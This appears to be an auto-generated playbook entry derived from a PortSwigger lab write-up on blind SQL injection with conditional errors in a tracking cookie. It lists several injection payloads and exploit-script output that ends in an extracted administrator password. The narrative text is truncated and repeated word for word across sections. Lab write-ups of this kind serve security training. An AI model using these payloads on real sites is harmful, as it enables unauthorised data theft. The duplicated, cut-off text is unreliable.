# Blind SQL injection with conditional errors

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-08E23EE0033E376F`
> Repository: siunam321/CTF-Writeups
> Original path: Portswigger-Labs/SQL-Injection/SQLi-12/README.md
> Source: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/SQL-Injection/SQLi-12/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `sql_injection`
**Platform:** Unknown
**Difficulty:** 

## Description

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Blind SQL injection with conditional errors! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆

## Concept

Welcome to my another writeup! In this Portswigger Labs lab, you'll learn: Blind SQL injection with conditional errors! Without further ado, let's dive in. Overall difficulty for me (From 1-10 stars): ★★★★☆☆☆☆☆☆

## Objective

Reproduce the documented solution for Blind SQL injection with conditional errors and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Exploitation
- Exploitation (command 2)
- Exploitation (command 3)

## Tools

python

## Phases

### exploitation: Exploitation

Home page: Tracking cookie: In the previous labs, we found that there is a blind SQL injection vulnerability in the tracking cookie. Let's try to modify the tracking cookie to a SQL injection payload! Umm... Nothing happends?? Let's take a step back. If we try to inject different boolean value(True/False), it makes no difference to the application's responses. In that case, we can try to trigger an error: We indeed triggered an error. Next, we need to find out it's really doing a SQL query: Stil

Documented artifact:
# Payload 1, triggering an unclosed quotation mark error 
YOUR_TRACKINGID'

# Payload 2, no error
YOUR_TRACKINGID''

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-12]
└─# python3 exploit.py
Error occurred
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-12]
└─# python3 exploit.py
No error
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-12]
└─# python3 exploit.py
Error occurred
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-12]
└─# python3 exploit.py
[+] administrator password: <REDACTED_SECRET>

### exploitation: Exploitation (command 2)

Home page: Tracking cookie: In the previous labs, we found that there is a blind SQL injection vulnerability in the tracking cookie. Let's try to modify the tracking cookie to a SQL injection payload! Umm... Nothing happends?? Let's take a step back. If we try to inject different boolean value(True/False), it makes no difference to the application's responses. In that case, we can try to trigger an error: We indeed triggered an error. Next, we need to find out it's really doing a SQL query: Stil

Documented artifact:
3UMSejaDQcnYpBjx'||(SELECT '')||'

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-12]
└─# python3 exploit.py
Error occurred
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-12]
└─# python3 exploit.py
No error
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-12]
└─# python3 exploit.py
Error occurred
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-12]
└─# python3 exploit.py
[+] administrator password: <REDACTED_SECRET>

### exploitation: Exploitation (command 3)

Home page: Tracking cookie: In the previous labs, we found that there is a blind SQL injection vulnerability in the tracking cookie. Let's try to modify the tracking cookie to a SQL injection payload! Umm... Nothing happends?? Let's take a step back. If we try to inject different boolean value(True/False), it makes no difference to the application's responses. In that case, we can try to trigger an error: We indeed triggered an error. Next, we need to find out it's really doing a SQL query: Stil

Documented artifact:
3UMSejaDQcnYpBjx'||(SELECT '' FROM dual)||'

**Expected:** ┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-12]
└─# python3 exploit.py
Error occurred
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-12]
└─# python3 exploit.py
No error
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-12]
└─# python3 exploit.py
Error occurred
...
┌──(root🌸siunam)-[~/ctf/Portswigger-Labs/SQL-Injection/SQLi-12]
└─# python3 exploit.py
[+] administrator password: <REDACTED_SECRET>

## Source

- Repository: `siunam321/CTF-Writeups`
- Path: `Portswigger-Labs/SQL-Injection/SQLi-12/README.md`
- Commit: `da3d58ac75cd60100efc9c824c55750688cd238e`
- URL: https://github.com/siunam321/CTF-Writeups/blob/da3d58ac75cd60100efc9c824c55750688cd238e/Portswigger-Labs/SQL-Injection/SQLi-12/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
